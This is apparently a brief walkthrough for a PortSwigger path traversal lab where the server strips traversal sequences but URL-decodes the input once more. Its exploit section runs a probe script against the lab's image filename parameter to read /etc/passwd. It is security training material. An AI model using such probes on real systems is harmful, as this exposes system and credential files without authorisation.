# File path traversal, traversal sequences stripped with superfluous URL-decode

https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode

## Exploit

1. `python -m lib.traversal.probe <lab-url> --path /image --param filename --file /etc/passwd`
2. Read the block whose body is the `/etc/passwd` text.
